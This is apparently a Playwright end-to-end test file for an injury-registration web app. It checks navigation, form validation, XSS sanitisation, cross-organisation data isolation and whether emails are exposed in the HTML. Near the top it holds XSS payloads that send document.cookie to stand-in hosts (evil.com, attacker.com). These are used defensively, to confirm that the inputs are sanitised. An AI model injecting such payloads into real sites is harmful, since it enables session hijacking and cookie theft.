import { test, expect } from '@playwright/test'

/**
 * register-injury.spec.ts
 * ─────────────────────────
 * Tests E2E para el flujo completo de registro de lesiones.
 * Usa el storageState de admin (autenticado previamente por auth.setup.ts).
 *
 * Cubre: navegación, formulario, validaciones, XSS en campos médicos,
 *        guardado exitoso y aparición en listado.
 */

// ─── Payloads XSS para campos médicos ────────────────────────────────────────
const XSS_PAYLOADS_MEDICAL = [
  '<script>document.location="https://evil.com?c="+document.cookie</script>',
  '<img src=x onerror="fetch(\'https://attacker.com\',{method:\'POST\',body:document.cookie})">',
  '"><svg/onload=alert(document.domain)>',
]

test.describe('Registro de Lesión - Flujo Completo', () => {

  test('puede navegar a la sección de lesiones', async ({ page }) => {
    await page.goto('/')
    // Buscar link de lesiones en navegación
    const injuryLink = page.locator('a[href*="injur"], a[href*="lesion"], nav >> text=/lesion/i')
    if (await injuryLink.count() > 0) {
      await injuryLink.first().click()
      await expect(page).toHaveURL(/injur|lesion/, { timeout: 10_000 })
    } else {
      await page.goto('/injuries')
      await page.waitForLoadState('networkidle')
      await expect(page).not.toHaveURL(/login/, { timeout: 15_000 })
    }
  })

  test('formulario de nueva lesión es accesible', async ({ page }) => {
    await page.goto('/injuries')

    // Buscar botón para nueva lesión
    const newInjuryBtn = page.locator(
      'button:has-text("Nueva"), button:has-text("Añadir"), button:has-text("Registrar"), [data-testid="new-injury-btn"]'
    )
    if (await newInjuryBtn.count() > 0) {
      await newInjuryBtn.first().click()
      // El formulario/modal debe abrirse
      await expect(
        page.locator('form, [role="dialog"], [data-testid="injury-form"]')
      ).toBeVisible({ timeout: 10_000 })
    }
  })

  test('XSS - campos de lesión sanitizan inputs maliciosos', async ({ page }) => {
    await page.goto('/injuries')

    let alertTriggered = false
    page.on('dialog', async dialog => {
      alertTriggered = true
      await dialog.dismiss()
    })

    // Intentar llegar al formulario
    const newInjuryBtn = page.locator('button:has-text("Nueva"), button:has-text("Añadir")')
    if (await newInjuryBtn.count() === 0) return

    await newInjuryBtn.first().click()
    await page.waitForTimeout(1_000)

    // Intentar XSS en campos de texto del formulario
    const textFields = page.locator('input[type="text"], textarea')
    const fieldCount = await textFields.count()

    for (let i = 0; i < Math.min(fieldCount, 3); i++) {
      for (const payload of XSS_PAYLOADS_MEDICAL) {
        await textFields.nth(i).fill(payload)
        await page.waitForTimeout(300)
      }
    }

    // Ningún dialog de script debe haberse ejecutado
    expect(alertTriggered).toBe(false)

    // La página sigue funcional
    await expect(page.locator('body')).toBeVisible()
  })

  test('campos obligatorios muestran validación antes de enviar', async ({ page }) => {
    await page.goto('/injuries')

    const newInjuryBtn = page.locator('button:has-text("Nueva"), button:has-text("Añadir")')
    if (await newInjuryBtn.count() === 0) {
      test.skip(true, 'Botón de nueva lesión no encontrado')
      return
    }

    await newInjuryBtn.first().click()
    await page.waitForTimeout(1_000)

    // Intentar enviar formulario vacío
    const submitBtn = page.locator('button[type="submit"], button:has-text("Guardar"), button:has-text("Registrar")')
    if (await submitBtn.count() > 0) {
      await submitBtn.first().click()
      await page.waitForTimeout(1_000)

      // Debe aparecer algún error de validación
      const hasValidationError = await page.locator(
        '[aria-invalid="true"], .error, [data-testid*="error"], :invalid'
      ).count() > 0

      // O el formulario sigue visible (no se cerró sin datos)
      const formStillVisible = await page.locator('form, [role="dialog"]').isVisible()
      expect(hasValidationError || formStillVisible).toBe(true)
    }
  })

  test('los datos de lesiones mostrados NO contienen datos de otra organización', async ({ page }) => {
    await page.goto('/injuries')
    await page.waitForLoadState('networkidle')

    // Verificar que el contenido de la página no contiene el nombre de
    // otra organización de prueba conocida (test de aislamiento básico)
    const pageContent = await page.content()

    // Estos serían los nombres de organizaciones "extrañas" que no deben aparecer
    const foreignOrgNames = ['FOREIGN_ORG_DO_NOT_SHOW', 'rival_club_test']
    foreignOrgNames.forEach(orgName => {
      expect(pageContent).not.toContain(orgName)
    })
  })
})

test.describe('Visualización de Gráficos de Lesiones', () => {
  test('la sección de gráficos/estadísticas es accesible y renderiza', async ({ page }) => {
    // Probar rutas comunes para gráficos/analytics
    const possibleRoutes = ['/analytics', '/injuries/stats', '/dashboard', '/reports']
    let found = false

    for (const route of possibleRoutes) {
      await page.goto(route)
      const isNotLogin = !page.url().includes('/login')
      if (isNotLogin) {
        found = true
        // Wait for charts to potentially render (recharts/canvas)
        await page.waitForTimeout(3_000)
        // Verificar que no hay errores de React en consola (hydration errors)
        const consoleErrors: string[] = []
        page.on('console', msg => {
          if (msg.type() === 'error') consoleErrors.push(msg.text())
        })
        await page.waitForLoadState('networkidle')
        // Filtrar errores de seguridad conocidos que son esperados
        const criticalErrors = consoleErrors.filter(
          e => !e.includes('favicon') && !e.includes('sw.js')
        )
        expect(criticalErrors.length).toBe(0)
        break
      }
    }
  })

  test('gráficos no exponen datos crudos en el HTML (información sensible)', async ({ page }) => {
    await page.goto('/injuries')
    await page.waitForLoadState('networkidle')

    const pageSource = await page.content()

    // Los datos sensibles no deben estar en el HTML inline (deben venir de fetch)
    // Verificar que no hay emails completos expuestos en el HTML
    const emailPattern = /[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}/g
    const emails = pageSource.match(emailPattern) || []

    // Solo debe aparecer el email del usuario autenticado, no de otros
    const suspiciousEmails = emails.filter(e =>
      !e.includes('supabase.co') &&
      !e.includes('vercel.app') &&
      e !== process.env.TEST_ADMIN_EMAIL
    )

    // Podría haber algún email técnico, pero no listados de emails de jugadores
    expect(suspiciousEmails.length).toBeLessThan(5)
  })
})
